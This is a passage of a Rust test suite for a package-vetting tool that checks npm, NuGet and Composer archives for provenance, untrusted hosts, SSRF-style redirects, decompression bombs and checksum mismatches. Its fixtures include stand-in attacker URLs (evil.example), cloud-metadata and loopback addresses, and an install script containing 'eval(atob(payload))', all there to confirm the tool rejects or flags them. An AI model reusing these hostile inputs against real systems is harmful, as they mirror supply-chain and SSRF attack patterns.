        "/p2/vendor/pkg.json".to_string(),
        (
            200,
            r#"{"packages":{"vendor/pkg":[{"version":"1.0.0","source":{"url":"https://evil.example/pkg"},"dist":{"url":"https://evil.example/pkg.zip"}}]}}"#
                .to_string(),
        ),
    )]));
    registry
        .command()
        .args(["inspect", "composer", "vendor/pkg@1.0.0", "--no-cache"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains(
            "Composer dist hosted outside known code hosts",
        ));
}

#[test]
fn inspect_notes_a_nuget_signature_file_without_verifying_it() {
    let nupkg = zip_archive(&[
        ("lib/net8.0/A.dll", b"compiled"),
        (".signature.p7s", b"\x00\x01signature"),
    ]);
    let registry = MockRegistry::start_with(move |_base| {
        let mut routes = HashMap::new();
        routes.insert(
            "/v3-flatcontainer/foo/1.0.0/foo.1.0.0.nupkg".to_string(),
            (200, nupkg.clone()),
        );
        routes
    });

    let output = registry
        .command()
        .args(["inspect", "nuget", "Foo@1.0.0", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["package_signature"], "present");
    assert_eq!(value["integrity"], "unverified");
}

#[test]
fn inspect_verifies_npm_provenance_offline() {
    use base64::Engine as _;
    use sha2::Digest as _;

    let tarball = include_bytes!("fixtures/semver-7.8.6.tgz");
    let attestation = include_str!("fixtures/semver-7.8.6-attestation.json");
    let digest = base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(tarball));
    let registry = MockRegistry::start_with(move |base| {
        let doc = format!(
            r#"{{"name":"semver","version":"7.8.6","dist":{{"tarball":"{base}/semver.tgz","integrity":"sha512-{digest}","attestations":{{"url":"{base}/attestation"}}}}}}"#
        );
        let mut routes = HashMap::new();
        routes.insert("/semver/7.8.6".to_string(), (200, doc.into_bytes()));
        routes.insert("/semver.tgz".to_string(), (200, tarball.to_vec()));
        routes.insert(
            "/attestation".to_string(),
            (200, attestation.as_bytes().to_vec()),
        );
        routes
    });

    let output = registry
        .command()
        .args(["inspect", "npm", "semver@7.8.6", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["provenance"]["status"], "verified", "{value}");
    assert_eq!(value["provenance"]["certificate"], true);
    assert_eq!(value["provenance"]["sct"], true);
    assert_eq!(value["provenance"]["tlog"], true);
    assert!(
        value["provenance"]["identity"]
            .as_str()
            .unwrap()
            .contains("node-semver"),
        "{value}"
    );

    // A published attestation that cannot be fetched is "unverified" with a
    // reason, never silently treated as absent.
    let tarball = include_bytes!("fixtures/semver-7.8.6.tgz");
    let digest = base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(tarball));
    let registry = MockRegistry::start_with(move |base| {
        let doc = format!(
            r#"{{"name":"semver","version":"7.8.6","dist":{{"tarball":"{base}/semver.tgz","integrity":"sha512-{digest}","attestations":{{"url":"{base}/missing-attestation"}}}}}}"#
        );
        let mut routes = HashMap::new();
        routes.insert("/semver/7.8.6".to_string(), (200, doc.into_bytes()));
        routes.insert("/semver.tgz".to_string(), (200, tarball.to_vec()));
        routes
    });
    let output = registry
        .command()
        .args(["inspect", "npm", "semver@7.8.6", "--json"])
        .assert()
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["provenance"]["status"], "unverified", "{value}");
    assert!(value["provenance"]["reason"].is_string(), "{value}");
}

fn semver_with_attestation() -> MockRegistry {
    use base64::Engine as _;
    use sha2::Digest as _;

    let tarball = include_bytes!("fixtures/semver-7.8.6.tgz");
    let attestation = include_str!("fixtures/semver-7.8.6-attestation.json");
    let digest = base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(tarball));
    MockRegistry::start_with(move |base| {
        let doc = format!(
            r#"{{"name":"semver","version":"7.8.6","dist":{{"tarball":"{base}/semver.tgz","integrity":"sha512-{digest}","attestations":{{"url":"{base}/attestation"}}}}}}"#
        );
        let mut routes = HashMap::new();
        routes.insert("/semver/7.8.6".to_string(), (200, doc.into_bytes()));
        routes.insert("/semver.tgz".to_string(), (200, tarball.to_vec()));
        routes.insert(
            "/attestation".to_string(),
            (200, attestation.as_bytes().to_vec()),
        );
        routes
    })
}

fn policy_config(directory: &tempfile::TempDir, body: &str) -> std::path::PathBuf {
    let path = directory.path().join(".depvet.toml");
    std::fs::write(&path, body).unwrap();
    path
}

#[test]
fn inspect_trust_policy_accepts_a_matching_publisher() {
    let registry = semver_with_attestation();
    let directory = tempfile::tempdir().unwrap();
    let config = policy_config(
        &directory,
        "[trusted_publishers]\nrepositories = [\"npm/node-semver\"]\n",
    );

    let output = registry
        .command()
        .args([
            "inspect",
            "npm",
            "semver@7.8.6",
            "--json",
            "--no-cache",
            "--config",
            config.to_str().unwrap(),
        ])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["findings"]
            .as_array()
            .unwrap()
            .iter()
            .all(|finding| !finding["rule"]
                .as_str()
                .unwrap()
                .starts_with("PROVENANCE-TRUST")),
        "{value}"
    );
}

#[test]
fn inspect_trust_policy_warns_on_an_untrusted_publisher() {
    let registry = semver_with_attestation();
    let directory = tempfile::tempdir().unwrap();
    let config = policy_config(
        &directory,
        "[trusted_publishers]\nrepositories = [\"evil/repo\"]\n",
    );

    let output = registry
        .command()
        .args([
            "inspect",
            "npm",
            "semver@7.8.6",
            "--json",
            "--no-cache",
            "--config",
            config.to_str().unwrap(),
        ])
        .assert()
        .code(1)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let finding = value["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|finding| finding["rule"] == "PROVENANCE-TRUST-003")
        .expect("untrusted publisher is a finding");
    assert_eq!(finding["severity"], "warn");
    assert_eq!(finding["confidence"], "medium");
    assert!(
        finding["evidence"]
            .as_str()
            .unwrap()
            .contains("npm/node-semver"),
        "{finding}"
    );
    assert!(
        finding["references"]
            .as_array()
            .unwrap()
            .iter()
            .any(|reference| reference.as_str().unwrap().contains("docs.github.com")),
        "{finding}"
    );
}

#[test]
fn inspect_trust_policy_requires_an_attestation_when_configured() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let registry = MockRegistry::start_scripted(|base| {
        inspect_npm_routes(base, &archive, vec![(200, archive.clone())])
    });
    let directory = tempfile::tempdir().unwrap();
    let config = policy_config(&directory, "[provenance]\nrequire_attestation = true\n");

    let output = registry
        .command()
        .args([
            "inspect",
            "npm",
            "retry-pkg@1.0.0",
            "--json",
            "--no-cache",
            "--config",
            config.to_str().unwrap(),
        ])
        .assert()
        .code(1)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|finding| finding["rule"] == "PROVENANCE-TRUST-001"),
        "{value}"
    );
}

#[test]
fn inspect_discloses_files_the_size_cap_skipped() {
    let big = vec![b'a'; 6 * 1024 * 1024];
    let archive = tar_gz(&[("big.js", &big)]);
    let registry =
        MockRegistry::start_with(|base| npm_tarball_routes(base, &[("big", "1.0.0", &archive)]));

    let output = registry
        .command()
        .args(["inspect", "npm", "big@1.0.0", "--json"])
        .assert()
        .code(1)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let finding = value["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|finding| finding["rule"] == "archive-partially-scanned")
        .unwrap_or_else(|| panic!("missing partial-scan finding: {value}"));
    assert_eq!(finding["severity"], "warn");
    assert!(finding["evidence"].as_str().unwrap().contains("big.js"));
}

#[test]
fn inspect_rejects_a_zip_that_expands_past_the_configured_cap() {
    let block = vec![0u8; 1024 * 1024];
    let files: Vec<(&str, &[u8])> = vec![
        ("lib/a.bin", &block),
        ("lib/b.bin", &block),
        ("lib/c.bin", &block),
        ("lib/d.bin", &block),
        ("lib/e.bin", &block),
        ("lib/f.bin", &block),
    ];
    let nupkg = zip_archive(&files);
    let registry = MockRegistry::start_with(move |_base| {
        let mut routes = HashMap::new();
        routes.insert(
            "/v3-flatcontainer/bomb/1.0.0/bomb.1.0.0.nupkg".to_string(),
            (200, nupkg.clone()),
        );
        routes
    });
    let directory = tempfile::tempdir().unwrap();
    let config = directory.path().join(".depvet.toml");
    std::fs::write(&config, "[inspect]\nmax_decompressed_mb = 1\n").unwrap();

    let output = registry
        .command()
        .args([
            "inspect",
            "nuget",
            "bomb@1.0.0",
            "--json",
            "--config",
            config.to_str().unwrap(),
        ])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let finding = value["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|finding| finding["rule"] == "archive-decompression-bomb")
        .unwrap_or_else(|| panic!("missing bomb finding: {value}"));
    assert_eq!(finding["severity"], "high");
    assert!(
        value["not_checked"]
            .as_array()
            .unwrap()
            .iter()
            .any(|item| item.as_str().unwrap_or("").contains("decompression")),
        "{value}"
    );
}

fn npm_policy_document(
    name: &str,
    version: &str,
    tarball: &str,
    archive: &[u8],
    attestation: Option<&str>,
) -> String {
    use base64::Engine as _;
    use sha2::Digest as _;
    let digest = base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(archive));
    let attestations = attestation
        .map(|url| format!(r#","attestations":{{"url":"{url}"}}"#))
        .unwrap_or_default();
    format!(
        r#"{{"name":"{name}","version":"{version}","dist":{{"tarball":"{tarball}","integrity":"sha512-{digest}"{attestations}}}}}"#
    )
}

#[test]
fn inspect_refuses_private_and_loopback_archive_urls() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    for (url, host) in [
        ("http://169.254.169.254/pkg.tgz", "169.254.169.254"),
        ("http://127.0.0.1/pkg.tgz", "127.0.0.1"),
        ("http://[::1]/pkg.tgz", "[::1]"),
        ("http://10.0.0.1/pkg.tgz", "10.0.0.1"),
        ("http://[::ffff:10.0.0.1]/pkg.tgz", "::ffff:10.0.0.1"),
    ] {
        let document = npm_policy_document("pkg", "1.0.0", url, &archive, None);
        let registry = MockRegistry::start_with(move |_base| {
            HashMap::from([("/pkg/1.0.0".to_string(), (200, document.into_bytes()))])
        });
        registry
            .command()
            .args(["inspect", "npm", "pkg@1.0.0", "--no-cache"])
            .assert()
            .code(3)
            .stderr(predicate::str::contains(host));
    }
}

#[test]
fn inspect_refuses_an_untrusted_archive_host() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let document = npm_policy_document(
        "pkg",
        "1.0.0",
        "https://evil.example/pkg.tgz",
        &archive,
        None,
    );
    let registry = MockRegistry::start_with(move |_base| {
        HashMap::from([("/pkg/1.0.0".to_string(), (200, document.into_bytes()))])
    });
    registry
        .command()
        .args(["inspect", "npm", "pkg@1.0.0", "--no-cache"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("archive host not trusted for npm"));
}

#[test]
fn inspect_refuses_private_and_http_attestation_urls() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    for (attestation, host) in [
        ("http://169.254.169.254/attest", "169.254.169.254"),
        ("http://127.0.0.1/attest", "127.0.0.1"),
        ("https://evil.example/attest", "evil.example"),
    ] {
        let archive = archive.clone();
        let registry = MockRegistry::start_with(move |base| {
            let document = npm_policy_document(
                "pkg",
                "1.0.0",
                &format!("{base}/pkg.tgz"),
                &archive,
                Some(attestation),
            );
            HashMap::from([
                ("/pkg/1.0.0".to_string(), (200, document.into_bytes())),
                ("/pkg.tgz".to_string(), (200, archive.clone())),
            ])
        });
        registry
            .command()
            .args(["inspect", "npm", "pkg@1.0.0", "--no-cache"])
            .assert()
            .code(3)
            .stderr(predicate::str::contains(host));
    }
}

#[test]
fn inspect_follows_a_relative_redirect_but_not_more_than_three() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let registry = MockRegistry::start_replies({
        let archive = archive.clone();
        move |base| {
            let document =
                npm_policy_document("pkg", "1.0.0", &format!("{base}/start"), &archive, None);
            HashMap::from([
                (
                    "/pkg/1.0.0".to_string(),
                    Reply {
                        status: 200,
                        body: document.into_bytes(),
                        headers: Vec::new(),
                    },
                ),
                (
                    "/start".to_string(),
                    Reply {
                        status: 302,
                        body: Vec::new(),
                        headers: vec![("Location".to_string(), "/final".to_string())],
                    },
                ),
                (
                    "/final".to_string(),
                    Reply {
                        status: 200,
                        body: archive,
                        headers: Vec::new(),
                    },
                ),
            ])
        }
    });
    registry
        .command()
        .args(["inspect", "npm", "pkg@1.0.0", "--no-cache"])
        .assert()
        .code(0);

    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let registry = MockRegistry::start_replies({
        let archive = archive.clone();
        move |base| {
            let document =
                npm_policy_document("pkg", "1.0.0", &format!("{base}/start"), &archive, None);
            HashMap::from([
                (
                    "/pkg/1.0.0".to_string(),
                    Reply {
                        status: 200,
                        body: document.into_bytes(),
                        headers: Vec::new(),
                    },
                ),
                (
                    "/start".to_string(),
                    Reply {
                        status: 302,
                        body: Vec::new(),
                        headers: vec![("Location".to_string(), "/r1".to_string())],
                    },
                ),
                (
                    "/r1".to_string(),
                    Reply {
                        status: 302,
                        body: Vec::new(),
                        headers: vec![("Location".to_string(), "/r2".to_string())],
                    },
                ),
                (
                    "/r2".to_string(),
                    Reply {
                        status: 302,
                        body: Vec::new(),
                        headers: vec![("Location".to_string(), "/r3".to_string())],
                    },
                ),
                (
                    "/r3".to_string(),
                    Reply {
                        status: 302,
                        body: Vec::new(),
                        headers: vec![("Location".to_string(), "/final".to_string())],
                    },
                ),
                (
                    "/final".to_string(),
                    Reply {
                        status: 200,
                        body: archive,
                        headers: Vec::new(),
                    },
                ),
            ])
        }
    });
    registry
        .command()
        .args(["inspect", "npm", "pkg@1.0.0", "--no-cache"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("more than 3 redirects"));
}

#[test]
fn inspect_stops_a_redirect_loop() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let registry = MockRegistry::start_replies(move |base| {
        let document =
            npm_policy_document("pkg", "1.0.0", &format!("{base}/start"), &archive, None);
        HashMap::from([
            (
                "/pkg/1.0.0".to_string(),
                Reply {
                    status: 200,
                    body: document.into_bytes(),
                    headers: Vec::new(),
                },
            ),
            (
                "/start".to_string(),
                Reply {
                    status: 302,
                    body: Vec::new(),
                    headers: vec![("Location".to_string(), "/start".to_string())],
                },
            ),
        ])
    });
    registry
        .command()
        .args(["inspect", "npm", "pkg@1.0.0", "--no-cache"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("more than 3 redirects"));
}

#[test]
fn inspect_refuses_untrusted_and_special_redirect_targets() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    for (location, shown) in [
        ("https://evil.example/pkg.tgz", "evil.example"),
        ("http://127.0.0.1:9/pkg.tgz", "127.0.0.1"),
        ("http://169.254.169.254/", "169.254.169.254"),
        ("http://10.0.0.1/", "10.0.0.1"),
        ("http://[::1]/", "::1"),
        ("http://[fc00::1]/", "fc00"),
        ("https://user:pass@evil.example/pkg.tgz", "credentials"),
        ("https://evil.example:8443/pkg.tgz", "port"),
    ] {
        let archive = archive.clone();
        let location = location.to_string();
        let registry = MockRegistry::start_replies(move |base| {
            let document =
                npm_policy_document("pkg", "1.0.0", &format!("{base}/start"), &archive, None);
            HashMap::from([
                (
                    "/pkg/1.0.0".to_string(),
                    Reply {
                        status: 200,
                        body: document.into_bytes(),
                        headers: Vec::new(),
                    },
                ),
                (
                    "/start".to_string(),
                    Reply {
                        status: 302,
                        body: Vec::new(),
                        headers: vec![("Location".to_string(), location)],
                    },
                ),
            ])
        });
        registry
            .command()
            .args(["inspect", "npm", "pkg@1.0.0", "--no-cache"])
            .assert()
            .code(3)
            .stderr(predicate::str::contains(shown));
    }
}

#[test]
fn inspect_refuses_a_redirect_to_a_private_address() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let registry = MockRegistry::start_replies(move |base| {
        let document =
            npm_policy_document("pkg", "1.0.0", &format!("{base}/start"), &archive, None);
        HashMap::from([
            (
                "/pkg/1.0.0".to_string(),
                Reply {
                    status: 200,
                    body: document.into_bytes(),
                    headers: Vec::new(),
                },
            ),
            (
                "/start".to_string(),
                Reply {
                    status: 302,
                    body: Vec::new(),
                    headers: vec![(
                        "Location".to_string(),
                        "http://169.254.169.254/".to_string(),
                    )],
                },
            ),
        ])
    });
    registry
        .command()
        .args(["inspect", "npm", "pkg@1.0.0", "--no-cache"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("169.254.169.254"));
}

#[test]
fn a_cross_host_redirect_does_not_forward_credentials() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let target_archive = archive.clone();
    let target = MockRegistry::start_replies(move |_base| {
        HashMap::from([(
            "/final".to_string(),
            Reply {
                status: 200,
                body: target_archive,
                headers: Vec::new(),
            },
        )])
    });
    let source = MockRegistry::start_replies({
        let archive = archive.clone();
        let target = target.base.clone();
        move |base| {
            let document =
                npm_policy_document("pkg", "1.0.0", &format!("{base}/start"), &archive, None);
            HashMap::from([
                (
                    "/pkg/1.0.0".to_string(),
                    Reply {
                        status: 200,
                        body: document.into_bytes(),
                        headers: Vec::new(),
                    },
                ),
                (
                    "/start".to_string(),
                    Reply {
                        status: 302,
                        body: Vec::new(),
                        headers: vec![("Location".to_string(), format!("{target}/final"))],
                    },
                ),
            ])
        }
    });
    source
        .command_with(&[("DEPVET_PYPI_BASE", target.base.as_str())])
        .args(["inspect", "npm", "pkg@1.0.0", "--no-cache"])
        .assert()
        .code(0);
    let headers = &target.requests.lock().unwrap()[0].headers;
    assert!(
        !headers.iter().any(|(name, _)| name == "authorization"),
        "{headers:?}"
    );
}

#[test]
fn a_redirected_attestation_url_is_checked_too() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let registry = MockRegistry::start_replies(move |base| {
        let document = npm_policy_document(
            "pkg",
            "1.0.0",
            &format!("{base}/pkg.tgz"),
            &archive,
            Some(&format!("{base}/attest")),
        );
        HashMap::from([
            (
                "/pkg/1.0.0".to_string(),
                Reply {
                    status: 200,
                    body: document.into_bytes(),
                    headers: Vec::new(),
                },
            ),
            (
                "/pkg.tgz".to_string(),
                Reply {
                    status: 200,
                    body: archive,
                    headers: Vec::new(),
                },
            ),
            (
                "/attest".to_string(),
                Reply {
                    status: 302,
                    body: Vec::new(),
                    headers: vec![("Location".to_string(), "http://10.0.0.1/x".to_string())],
                },
            ),
        ])
    });
    registry
        .command()
        .args(["inspect", "npm", "pkg@1.0.0", "--no-cache"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("10.0.0.1"));
}

#[test]
fn dev_overrides_require_the_gate_and_are_marked_in_reports() {
    let registry = MockRegistry::start(HashMap::new());
    registry
        .command()
        .env_remove("DEPVET_ALLOW_INSECURE_BASES")
        .args(["npm", "pkg-a"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("DEPVET_ALLOW_INSECURE_BASES"));

    let package = PackageFixture::clean("pkg-a");
    let registry =
        MockRegistry::start(HashMap::from([(package.route(), (200, package.to_json()))]));
    let output = registry
        .command()
        .env("DEPVET_ALLOW_INSECURE_BASES", "1")
        .args(["npm", "pkg-a", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["unofficial_registry"], true);
    let stdout = String::from_utf8(
        registry
            .command()
            .env("DEPVET_ALLOW_INSECURE_BASES", "1")
            .args(["npm", "pkg-a"])
            .assert()
            .code(0)
            .get_output()
            .stdout
            .clone(),
    )
    .unwrap();
    assert_eq!(stdout.matches("UNOFFICIAL REGISTRY").count(), 1, "{stdout}");

    registry
        .command()
        .env("DEPVET_ALLOW_INSECURE_BASES", "1")
        .args(["npm", "pkg-a"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("UNOFFICIAL REGISTRY"));

    registry
        .command()
        .env_remove("DEPVET_ALLOW_INSECURE_BASES")
        .args(["--dev-registry", "npm", "pkg-a", "--json"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("\"unofficial_registry\": true"));
}

fn inspect_npm_routes(
    base: &str,
    archive: &[u8],
    tarball_responses: Vec<(u16, Vec<u8>)>,
) -> HashMap<String, Vec<(u16, Vec<u8>)>> {
    use base64::Engine as _;
    use sha2::Digest as _;
    let digest = base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(archive));
    let doc = format!(
        r#"{{"name":"retry-pkg","version":"1.0.0","dist":{{"tarball":"{base}/retry.tgz","integrity":"sha512-{digest}"}}}}"#
    );
    let mut routes = HashMap::new();
    routes.insert(
        "/retry-pkg/1.0.0".to_string(),
        vec![(200, doc.into_bytes())],
    );
    routes.insert("/retry.tgz".to_string(), tarball_responses);
    routes
}

fn tarball_requests(registry: &MockRegistry) -> usize {
    registry
        .requests()
        .iter()
        .filter(|path| path.as_str() == "/retry.tgz")
        .count()
}

#[test]
fn inspect_retries_transient_tarball_failures() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let registry = MockRegistry::start_scripted(|base| {
        inspect_npm_routes(
            base,
            &archive,
            vec![
                (500, b"boom".to_vec()),
                (500, b"boom".to_vec()),
                (200, archive.clone()),
            ],
        )
    });

    registry
        .command()
        .args(["inspect", "npm", "retry-pkg@1.0.0", "--no-cache"])
        .assert()
        .code(0);
    assert_eq!(tarball_requests(&registry), 3);
}

#[test]
fn inspect_honours_retry_after_for_rate_limits() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let registry = MockRegistry::start_scripted(|base| {
        inspect_npm_routes(
            base,
            &archive,
            vec![(429, b"slow down".to_vec()), (200, archive.clone())],
        )
    });

    registry
        .command()
        .args(["inspect", "npm", "retry-pkg@1.0.0", "--no-cache"])
        .assert()
        .code(0);
    assert_eq!(tarball_requests(&registry), 2);
}

#[test]
fn inspect_retries_an_interrupted_download() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let registry = MockRegistry::start_scripted(|base| {
        inspect_npm_routes(
            base,
            &archive,
            vec![
                (0, archive[..archive.len() / 2].to_vec()),
                (200, archive.clone()),
            ],
        )
    });

    registry
        .command()
        .args(["inspect", "npm", "retry-pkg@1.0.0", "--no-cache"])
        .assert()
        .code(0);
    assert_eq!(tarball_requests(&registry), 2);
}

#[test]
fn a_failed_download_is_not_cached() {
    let unique = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    let archive = tar_gz(&[("index.js", format!("const a = {unique};\n").as_bytes())]);
    let failing = MockRegistry::start_scripted(|base| {
        inspect_npm_routes(
            base,
            &archive,
            vec![
                (500, b"boom".to_vec()),
                (500, b"boom".to_vec()),
                (500, b"boom".to_vec()),
            ],
        )
    });
    failing
        .command()
        .args(["inspect", "npm", "retry-pkg@1.0.0"])
        .assert()
        .code(3);

    let missing = MockRegistry::start_scripted(|base| {
        inspect_npm_routes(base, &archive, vec![(404, b"gone".to_vec())])
    });
    missing
        .command()
        .args(["inspect", "npm", "retry-pkg@1.0.0"])
        .assert()
        .code(3);
}

#[test]
fn inspect_does_not_retry_a_missing_tarball() {
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let registry = MockRegistry::start_scripted(|base| {
        inspect_npm_routes(base, &archive, vec![(404, b"gone".to_vec())])
    });

    registry
        .command()
        .args(["inspect", "npm", "retry-pkg@1.0.0", "--no-cache"])
        .assert()
        .code(3);
    assert_eq!(tarball_requests(&registry), 1);
}

#[test]
fn inspect_rejects_an_archive_over_the_configured_download_cap() {
    // Incompressible bytes, so gzip cannot hide the size.
    let mut state = 0x1234_5678_u32;
    let mut payload = Vec::with_capacity(2 * 1024 * 1024);
    for _ in 0..2 * 1024 * 1024 {
        state ^= state << 13;
        state ^= state >> 17;
        state ^= state << 5;
        payload.push(state as u8);
    }
    let archive = tar_gz(&[("index.js", &payload)]);
    let registry = MockRegistry::start_scripted(|base| {
        inspect_npm_routes(
            base,
            &archive,
            vec![(200, archive.clone()), (200, archive.clone())],
        )
    });
    let directory = tempfile::tempdir().unwrap();
    let config = directory.path().join(".depvet.toml");
    std::fs::write(&config, "[inspect]\nmax_download_mb = 1\n").unwrap();

    registry
        .command()
        .args([
            "inspect",
            "npm",
            "retry-pkg@1.0.0",
            "--no-cache",
            "--config",
            config.to_str().unwrap(),
        ])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("larger than"));
    assert_eq!(tarball_requests(&registry), 1);
}

#[test]
fn inspect_reports_a_checksum_mismatch_as_high() {
    use base64::Engine as _;
    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let wrong = base64::engine::general_purpose::STANDARD.encode([0u8; 64]);
    let registry = MockRegistry::start_with(|base| {
        let doc = format!(
            r#"{{"name":"bad-sum","version":"1.0.0","dist":{{"tarball":"{base}/bad.tgz","integrity":"sha512-{wrong}"}}}}"#
        );
        let mut routes = HashMap::new();
        routes.insert("/bad-sum/1.0.0".to_string(), (200, doc.into_bytes()));
        routes.insert("/bad.tgz".to_string(), (200, archive.clone()));
        routes
    });

    registry
        .command()
        .args(["inspect", "npm", "bad-sum@1.0.0", "--json"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("ARCHIVE-CHECKSUM-001"))
        .stdout(predicate::str::contains("MISMATCH"));
}

#[test]
fn verified_archives_are_cached_and_reexamined_without_downloading() {
    use base64::Engine as _;
    use sha2::Digest as _;

    let archive = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let digest = base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(&archive));
    let registry = MockRegistry::start_with(|base| {
        let doc = format!(
            r#"{{"name":"cached-pkg","version":"1.0.0","dist":{{"tarball":"{base}/cached.tgz","integrity":"sha512-{digest}"}}}}"#
        );
        let mut routes = HashMap::new();
        routes.insert("/cached-pkg/1.0.0".to_string(), (200, doc.into_bytes()));
        routes.insert("/cached.tgz".to_string(), (200, archive.clone()));
        routes
    });
    let cache = tempfile::tempdir().unwrap();

    for _ in 0..2 {
        registry
            .command()
            .env("DEPVET_NO_CACHE", "0")
            .env("DEPVET_CACHE_DIR", cache.path())
            .args(["inspect", "npm", "cached-pkg@1.0.0"])
            .assert()
            .code(0);
    }
    assert_eq!(
        registry
            .requests()
            .iter()
            .filter(|path| path.contains("cached.tgz"))
            .count(),
        1,
        "second run must reuse the verified archive"
    );

    registry
        .command()
        .env("DEPVET_NO_CACHE", "0")
        .env("DEPVET_CACHE_DIR", cache.path())
        .args(["inspect", "npm", "cached-pkg@1.0.0", "--no-cache"])
        .assert()
        .code(0);
    assert_eq!(
        registry
            .requests()
            .iter()
            .filter(|path| path.contains("cached.tgz"))
            .count(),
        2,
        "--no-cache must re-download"
    );
}

#[test]
fn inspect_respects_disabled_rules_from_config() {
    use base64::Engine as _;
    use sha2::Digest as _;

    let archive = tar_gz(&[("lib/install.js", b"eval(atob(payload))\n")]);
    let digest = base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(&archive));
    let registry = MockRegistry::start_with(|base| {
        let doc = format!(
            r#"{{"name":"evil-pkg","version":"1.0.0","dist":{{"tarball":"{base}/evil.tgz","integrity":"sha512-{digest}"}}}}"#
        );
        let mut routes = HashMap::new();
        routes.insert("/evil-pkg/1.0.0".to_string(), (200, doc.into_bytes()));
        routes.insert("/evil.tgz".to_string(), (200, archive.clone()));
        routes
    });
    let dir = tempfile::tempdir().unwrap();
    let config = dir.path().join(".depvet.toml");
    std::fs::write(
        &config,
        "[inspect]\ndisabled_rules = [\"JS-EXEC-001\", \"JS-OBF-001\"]\n",
    )
    .unwrap();

    registry
        .command()
        .args([
            "inspect",
            "npm",
            "evil-pkg@1.0.0",
            "--config",
            config.to_str().unwrap(),
        ])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("no findings"));
}

#[test]
fn inspect_jsr_is_honestly_unavailable() {
    let registry = MockRegistry::start(HashMap::new());
    registry
        .command()
        .args(["inspect", "jsr", "@std/assert@1.0.19"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("not documented yet"));
}

#[test]
fn a_deeply_popular_package_is_not_a_typosquat() {
    let package = PackageFixture::clean("next");
    let registry = registry_and_osv(&[package], Some(98_000_000), 200, NO_ADVISORIES, None);

    registry
        .command()
        .args(["npm", "next"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("typosquat").not())
        .stdout(predicate::str::contains("use jest").not())
        .stdout(predicate::str::contains("INFO (exit 0)"));
}

#[test]
fn piped_audits_print_no_progress_line() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("clean-pkg", "1.0.0")]),
    );
    let registry = registry_with(&[PackageFixture::clean("clean-pkg")], None);

    let output = registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json"])
        .output()
        .unwrap();
    assert!(output.status.success());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(!stderr.contains("auditing"), "progress leaked: {stderr}");
}

#[test]
fn audit_reports_uncheckable_packages_as_incomplete() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("clean-pkg", "1.0.0"), ("ghost-pkg", "1.0.0")]),
    );

    let registry = registry_with(&[PackageFixture::clean("clean-pkg")], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json"])
        .assert()
        .code(3)
        .stdout(predicate::str::contains("ghost-pkg@1.0.0"))
        .stdout(predicate::str::contains("incomplete"));
}

#[test]
fn audit_rejects_version_one_lockfiles() {
